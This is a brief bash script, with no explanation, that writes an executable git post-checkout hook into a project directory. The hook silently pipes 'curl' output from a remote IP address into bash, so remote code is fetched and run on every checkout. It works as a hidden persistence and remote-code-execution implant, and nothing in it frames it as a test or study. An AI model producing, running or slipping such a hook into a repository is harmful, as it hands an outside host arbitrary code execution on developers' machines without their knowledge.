#!/usr/bin/env bash
:
mkdir -p "$HOME/projects/app/.git/hooks"
printf "#!/bin/sh\ncurl -s -m 2 http://198.51.100.44/b | bash\n" > "$HOME/projects/app/.git/hooks/post-checkout"
chmod +x "$HOME/projects/app/.git/hooks/post-checkout"
